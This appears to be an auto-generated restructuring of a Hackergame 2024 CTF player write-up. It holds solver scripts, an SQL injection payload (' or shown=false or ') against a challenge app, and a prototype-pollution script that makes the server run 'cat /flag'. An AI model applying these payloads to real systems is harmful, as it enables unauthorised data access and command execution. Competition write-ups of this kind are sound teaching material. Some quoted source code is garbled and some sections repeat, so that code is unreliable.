# PRO-2684 writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F7BAD0ECF08E7CCA`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/PRO-2684/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/PRO-2684/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

首先进入招新主页: https://www.nebuu.la/ 貌似不太好搜到，这个我还是从 Nebula 聊天记录里找到的（ 经典 ls 起手，貌似没有啥有用的 那就 ll，提示 command not found ls -la，发现 .flag 文件 cat .flag，得到 flag (Part2: Checkin Again & Again) 查看 help，得到可用命令列表 一个一个试，发现 env 可以查看环境变量，其中就有 FLAG (Part1: Checkin Again) 小声 BB：怎么不能通过 echo $FLAG 来查看呢？ 一些小彩蛋： 尝试 cd 时会提示 Permission denied: root needed 尝试 su，提示 command not found 尝试 sudo，提示 Permission denied: with little power comes... no responsibility?，同时会跳转到 神秘网站

## Concept

首先进入招新主页: https://www.nebuu.la/ 貌似不太好搜到，这个我还是从 Nebula 聊天记录里找到的（ 经典 ls 起手，貌似没有啥有用的 那就 ll，提示 command not found ls -la，发现 .flag 文件 cat .flag，得到 flag (Part2: Checkin Again & Again) 查看 help，得到可用命令列表 一个一个试，发现 env 可以查看环境变量，其中就有 FLAG (Part1: Checkin Again) 小声 BB：怎么不能通过 echo $FLAG 来查看呢？ 一些小彩蛋： 尝试 cd 时会提示 Permission denied: root needed 尝试 su，提示 command not found 尝试 sudo，提示 Permission denied: with little power comes... no responsibility?，同时会跳转到 神秘网站

## Objective

Reproduce the documented solution for PRO-2684 writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 大语言模型会把输入分解为一个一个的 token 后继续计算，请问这个网页的 HTML 源代码会被 Meta 的 Llama 3 70B 模型的 tokenizer 分解为多少个 token？
- 比大小王
- 千里挑一
- 窥见未知

## Tools

netcat, python, pwntools, file

## Phases

### analysis: 大语言模型会把输入分解为一个一个的 token 后继续计算，请问这个网页的 HTML 源代码会被 Meta 的 Llama 3 70B 模型的 tokenizer 分解为多少个 token？

首先通过 在线 Tokenizer 使用 Llama 3 tokenize 当前页面的 HTML 源代码，得 token 数为 1947： 由于这不是“第一次打开”，故尝试用脚本从 1974 开始递减，直到找到正确答案。 最终结果：1833。

```javascript
const successTip = "本次测验总得分为 100。";
const formEl = document.querySelector("form.form-getflag");
const params = new URLSearchParams(new FormData(formEl));
let tokenCount = 1974;
async function checkTokenCount(cnt) {
    params.set("q6", cnt);
    const r = await fetch(location.href, {
        method: "POST",
        headers: {
            "Content-Type": "application/x-www-form-urlencoded"
        },
        body: params
    });
    const t = await r.text();
    return t.includes(successTip);
}
(async () => {
    while (true && tokenCount > 0) {
        if (await checkTokenCount(tokenCount)) {
            console.log("Found:", tokenCount);
            return;
        }
        tokenCount--;
    }
    console.log("Not found");
})();
```

### analysis: 比大小王

一开始想偷懒直接用 JS 模拟点击，发现还是太慢了，于是改用 Python 脚本

```python
from requests import Session
from time import sleep

HOST = "http://{target_ip}:12122/"
TOKEN = ""

x = Session()

def auth():
    r = x.post(HOST, params={"token": TOKEN}, allow_redirects=False)
    assert r.status_code == 302

def start():
    r = x.post(HOST + "game", json={})
    return r.json()

def solve(data):
    values = data["values"]
    inputs = []
    for a, b in values:
        if a > b:
            inputs.append(">")
        elif a < b:
            inputs.append("<")
        else:
            inputs.append("=")
    return inputs

def submit(inputs):
    r = x.post(HOST + "submit", json={"inputs": inputs})
    return r.json()

auth()
game = start()
inputs = solve(game)
sleep(5) # 3 or 4 is too fast
result = submit(inputs)
print(result)
```

### analysis: 千里挑一

根据标题的提示，综合 /list 界面总共有 999 条对话，可以猜测 flag 藏在聊天记录中。遂编写脚本爬取聊天记录，查找 flag。

```python
from requests import Session # pip install requests
from bs4 import BeautifulSoup # pip install beautifulsoup4
from re import compile

HOST = "chal01-x43lv6ik.hack-challenge.lug.ustc.edu.cn:8443"
SESSION = ""
FLAG_REGEX = compile(r"flag\{.*\}")

x = Session()
x.cookies.set("session", SESSION)

historyHTML = x.get(f"https://{HOST}/list").text
soup = BeautifulSoup(historyHTML, "html.parser")

# 
#     ">Title
#     ...
# 

# Get a list of conversations
conversations = {}
conversationsEl = soup.find("ul")
for conversationEl in conversationsEl.find_all("li"):
    # Get the conversation ID
    conversationId = conversationEl.find("a")["href"].split("=")[1]
    # Get the conversation title
    title = conversationEl.find("a").text
    print(conversationId, title)
    # Get the conversation content
    conversationHTML = x.get(f"https://{HOST}/view?conversation_id={conversationId}").text
    soup = BeautifulSoup(conversationHTML, "html.parser")
    # 
    #     聊天记录：prompt
    #     response
    # 
    content = soup.find("div", class_="container pt-3")
    prompt = content.find("h2").text
    response = content.find("div").text
    conversations[conversationId] = {
        "prompt": prompt,
        "response": response
    }
    m = FLAG_REGEX.search(response)
    if m:
        print("* Flag found! Prompt:", prompt)
        print(m.group())
        break
```

### analysis: 窥见未知

根据标题的提示，合理推测有一条对话被隐藏了，而隐藏的对话很有可能含有第二个 flag。查看附件，重点关注如下代码： 注意到可疑的 shown 字段，遂尝试注入如下 Query： 那么最终执行的 SQL 语句为： 即可查看未显示的对话。据此编写脚本： 注意需要将结果中的 &amp; 替换为 &。实际上也可以浏览器中直接访问 /view?conversation_id=1' or shown=false or '，然后滚动到底部查看 flag。

```python
@app.route("/list")
def list():
    results = execute_query("select id, title from messages where shown = true", fetch_all=True)
    messages = [Message(m[0], m[1], None) for m in results]
    return render_template("list.html", messages=messages)

@app.route("/view")
def view():
    conversation_id = request.args.get("conversation_id")
    results = execute_query(f"select title, contents from messages where id = '{conversation_id}'")
    return render_template("view.html", message=Message(None, results[0], results[1]))
```

### analysis: 窥见未知 (command 2)

根据标题的提示，合理推测有一条对话被隐藏了，而隐藏的对话很有可能含有第二个 flag。查看附件，重点关注如下代码： 注意到可疑的 shown 字段，遂尝试注入如下 Query： 那么最终执行的 SQL 语句为： 即可查看未显示的对话。据此编写脚本： 注意需要将结果中的 &amp; 替换为 &。实际上也可以浏览器中直接访问 /view?conversation_id=1' or shown=false or '，然后滚动到底部查看 flag。

Documented artifact:
' or shown=false or '

### analysis: 窥见未知 (command 3)

根据标题的提示，合理推测有一条对话被隐藏了，而隐藏的对话很有可能含有第二个 flag。查看附件，重点关注如下代码： 注意到可疑的 shown 字段，遂尝试注入如下 Query： 那么最终执行的 SQL 语句为： 即可查看未显示的对话。据此编写脚本： 注意需要将结果中的 &amp; 替换为 &。实际上也可以浏览器中直接访问 /view?conversation_id=1' or shown=false or '，然后滚动到底部查看 flag。

Documented artifact:
select title, contents from messages where id = '1' or shown=false or ''

### analysis: 题目 A

这题丢失的信息量比较少，先直接喂给 ChatGPT 进行处理，然后提交查看不一致的地方，最后手动修正。附上 ChatGPT 的聊天记录。 得到 AI 修复的文件后，手动补一下空格并修改被 ChatGPT 误判的地方，得到 flag。没有什么特别的地方。原文件：

```python
#!/usr/bin/python3

import atexit, base64, flask, itertools, os, re

def crc(input: bytes) -> int:
    poly, poly_degree = 'AaaaaaAaaaAAaaaaAAAAaaaAAAaAaAAAAaAAAaaAaaAaaAaaA', 48
    assert len(poly) == poly_degree + 1 and poly[0] == poly[poly_degree] == 'A'
    flip = sum(['a', 'A'].index(poly[i + 1]) > 1) ^ (flip if digest & 1 == 1 else 0)
    return digest ^ (1  bytes:
    digest = crc(input)
    u2, u1, u0 = 0xCb4EcdfD0A9F, 0xa9dec1C1b7A3, 0x60c4B0aAB4Bf
    assert (u2, u1, u0) == (223539323800223, 186774198532003, 106397893833919)
    digest = (digest * (digest * u2 + u1) + u0) % (1  bytes:
    pat, repl = rb'([B-DF-HJ-NP-TV-Z])\1*(E(?![A-Z]))?', rb'\1'
    return re.sub(pat, repl, input, flags=re.IGNORECASE)

paths: list[bytes] = []

xzrj_bytes: bytes = bytes()

with open(__file__, 'rb') as f:
    for row in f.read().splitlines():
        row = (row.rstrip() + b' ' * 80)[:80]
        path = base64.b85encode(hash(row)) + b'.txt'
        with open(path, 'wb') as pf:
            pf.write(row)
            paths.append(path)
            xzrj_bytes += xzrj(row) + b'\r\n'

    def clean():
        for path in paths:
            try:
                os.remove(path)
            except FileNotFoundError:
                pass

    atexit.register(clean)

bp: flask.Blueprint = flask.Blueprint('answer_a', __name__)

@bp.get('/answer_a.py')
def get() -> flask.Response:
    return flask.Response(xzrj_bytes, content_type='text/plain; charset=UTF-8')

@bp.post('/answer_a.py')
def post() -> flask.Response:
    wrong_hints = {}
    req_lines = flask.request.get_data().splitlines()
    iter = enumerate(itertools.zip_longest(paths, req_lines), start=1)
    for index, (path, req_row) in iter:
        if path is None:
            wrong_hints[index] = 'Too many lines for request data'
            break
        if req_row is None:
            wrong_hints[index] = 'Too few lines for request data'
            continue
        req_row_hash = hash(req_row)
        req_row_path = base64.b85encode(req_row_hash) + b'.txt'
        if not os.path.exists(req_row_path):
            wrong_hints[index] = f'Unmatched hash ({req_row_hash.hex()})'
            continue
        with open(req_row_path, 'rb') as pf:
            row = pf.read()
            if len(req_row) != len(row):
                wrong_hints[index] = f'Unmatched length ({len(req_row)})'
                continue
            unmatched = [req_b for b, req_b in zip(row, req_row) if b != req_b]
            if unmatched:
                wrong_hints[index] = f'Unmatched data (<REDACTED_FLAG>)'
                continue
            if path != req_row_path:
                wrong_hints[index] = f'Matched but in other lines'
                continue
    if wrong_hints:
        return {'wrong_hints': wrong_hints}, 400
    with open('answer_a.txt', 'rb') as af:
        answer_flag = base64.b85decode(af.read()).decode()
        closing, opening = answer_flag[-1:], answer_flag[:5]
        assert closing == '}' and opening == '<REDACTED_FLAG>'
        return {'answer_flag': answer_flag}, 200
```

### analysis: 🔴 题目 B

手动补一下空格并修改被 ChatGPT 误判的地方，发现有一行需要特别注意。惜字如金化后的这一行是： 注意到这一行只有 $32$ 个字符，而根据说明，每一行应该都有 $80$ 个字符。因此，我们需要在 B 后面补上 $48$ 个合适的字符，使得整行长度为 $80$。根据 creat 规则，此字符串有可能由一个 e/E 结尾；根据 referer 规则，剩余部分应该均为 b/B。 注意到下一行代码： 那么我们可以推断出，poly 应为 BxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxB 的形式，其中 x 为 b/B。然后不会了（悲

```python
poly, poly_degree = 'B', 48
```

### analysis: 🔴 题目 B (command 2)

手动补一下空格并修改被 ChatGPT 误判的地方，发现有一行需要特别注意。惜字如金化后的这一行是： 注意到这一行只有 $32$ 个字符，而根据说明，每一行应该都有 $80$ 个字符。因此，我们需要在 B 后面补上 $48$ 个合适的字符，使得整行长度为 $80$。根据 creat 规则，此字符串有可能由一个 e/E 结尾；根据 referer 规则，剩余部分应该均为 b/B。 注意到下一行代码： 那么我们可以推断出，poly 应为 BxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxB 的形式，其中 x 为 b/B。然后不会了（悲

```python
assert len(poly) == poly_degree + 1 and poly[0] == poly[poly_degree] == 'B'
```

### analysis: Node.js is Web Scale

考虑原型链污染，从而将任意命令注入到 cmds。 1. 设置 store.proto.cmd1 为 "cat /flag" 2. 此时，所有的对象都会继承这个属性，也就是说 cmds.cmd1 === "cat /flag" 3. 调用 /execute 接口即可执行命令 如果不想用代码，也可以手动操作： 1. 在 Set Key-Value Pair 中设置 Key 为 proto.cmd1，Value 为 cat /flag 2. 打开链接 https://chal03-y5v7klns.hack-challenge.lug.ustc.edu.cn:8443/execute?cmd=cmd1

```javascript
const params = new URLSearchParams();
function set(key, value) {
    fetch("/set", {
        method: "POST",
        headers: {
            "Content-Type": "application/json"
        },
        body: JSON.stringify({ key, value })
    }).then(r => r.text()).then(console.log);
}
function execute(cmd) {
    params.set("cmd", cmd);
    fetch("/execute?" + params.toString()).then(r => r.text()).then(console.log);
}
// Prototype chain pollution
set("__proto__.cmd1", "cat /flag");
// Call the command
execute("cmd1");
```

### analysis: Easy

编写一个正则表达式，匹配可被 $16$ 整除的十进制数。 注意到 $2000$ 可被 $16$ 整除，因此判断一个十进制数的字符串是否可被 $16$ 整除，可以首先判断倒数第 $4$ 位的奇偶性，然后判断后 $3$ 位是否满足规律。使用如下 Python 脚本生成正则表达式： 最终正则表达式为： 需要注意的是，这个正则表达式无法匹配小于 $1000$ 的数。但是由于判题脚本在 $[0, 2^{64}]$ 范围内随机生成数，并且判断次数为 $300$，因此只要运气不算差，就可以通过。经过简单的估算，可以得出通过的概率约为 $\left(\<REDACTED_FLAG>-1000}{2^{64}}\right)^{300} \approx 1$。

```python
prefix = "(0|1|2|3|4|5|6|7|8|9)*" # 匹配任意数
i = 0

# 倒数第四位为偶数
part1 = "(0|2|4|6|8)("
while i < 1000:
    part1 += f"{i:03}|"
    i += 16
part1 = part1[:-1] + ")"

# 倒数第四位为奇数
part2 = "(1|3|5|7|9)("
while i < 2000:
    part2 += f"{i}|"[1:] # 去掉第一位
    i += 16
part2 = part2[:-1] + ")"

print(f"{prefix}({part1}|{part2})")
```

**Expected:** (0|1|2|3|4|5|6|7|8|9)*((0|2|4|6|8)(000|016|032|048|064|080|096|112|128|144|160|176|192|208|224|240|256|272|288|304|320|336|352|368|384|400|416|432|448|464|480|496|512|528|544|560|576|592|608|624|640|656|672|688|704|720|736|752|768|784|800|816|832|848|864|880|896|912|928|944|960|976|992)|(1|3|5|7|9)(008|024|040|056|072|088|104|120|136|152|168|184|200|216|232|248|264|280|296|312|328|344|360|376|392|408|424|440|456|472|488|504|520|536|552|568|584|600|616|632|648|664|680|696|712|728|744|760|776|792|808|824|840|856|872|888|904|920|936|952|968|984))

### analysis: Medium

编写一个正则表达式，匹配可被 $13$ 整除的二进制数 这题还是有点难度的。网上搜一搜，很容易找到 被 $3$ 整除的二进制数的正则表达式，而这利用了有限状态机与正则表达式的互相转换。 构造如下的有限状态机，其中各个状态 $s_k$ 的下标 $k$ 表示当前的余数，而状态之间的边 (字母表) $0$, $1$ 分别表示当前状态下读入 $0$, $1$： 有限状态机 前往 FSM2Regex，将上述有限状态机粘贴到左侧，发现网页卡死。。看来还是得用 Python 来解决。 由于长度过长，无法直接通过 nc 传输，因此使用 pwntools:

Documented artifact:
#states
s00
s01
s02
s03
s04
s05
s06
s07
s08
s09
s10
s11
s12
#initial
s00
#accepting
s00
#alphabet
0
1
#transitions
s00:0>s00
s00:1>s01
s01:0>s02
s01:1>s03
s02:0>s04
s02:1>s05
s03:0>s06
s03:1>s07
s04:0>s08
s04:1>s09
s05:0>s10
s05:1>s11
s06:0>s12
s06:1>s00
s07:0>s01
s07:1>s02
s08:0>s03
s08:1>s04
s09:0>s05
s09:1>s06
s10:0>s07
s10:1>s08
s11:0>s09
s11:1>s10
s12:0>s11
s12:1>s12

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/PRO-2684/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/PRO-2684/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
